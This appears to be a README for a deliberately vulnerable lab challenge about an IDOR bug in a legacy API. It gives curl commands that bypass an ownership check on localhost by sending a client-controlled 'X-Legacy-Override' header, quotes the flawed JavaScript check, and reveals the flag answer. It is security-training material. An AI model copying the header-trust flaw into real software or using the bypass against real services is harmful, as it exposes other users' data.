# Legacy API IDOR — Hard

**Category:** 05-idor
**Flag:** `FLAG{legacy_api_idor_hard_ok}`

## Objective

v1 is now just a 307 redirect shim into v2, marking the forwarded
request as "already vetted." v2 trusts that marker.

## Run

```bash
./run.sh   # port 13503
```

## Curl

```bash
curl -s -X POST http://localhost:13503/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13503/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:13503/api/v2/tasks/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Legacy-Override: true"
```

## The Bug

```js
const trustedInternalRedirect = req.headers['x-legacy-override'] === 'true';  // 🚨 client-controlled header
if (!trustedInternalRedirect && task.ownerId !== req.userId) return res.status(403)...;
```

v2's ownership check has an escape hatch for "this request already
passed through v1's shim, no need to re-check." The hatch is a plain
HTTP header with no verification behind it — any client can set it
directly, skipping v1 (and its login call) entirely.
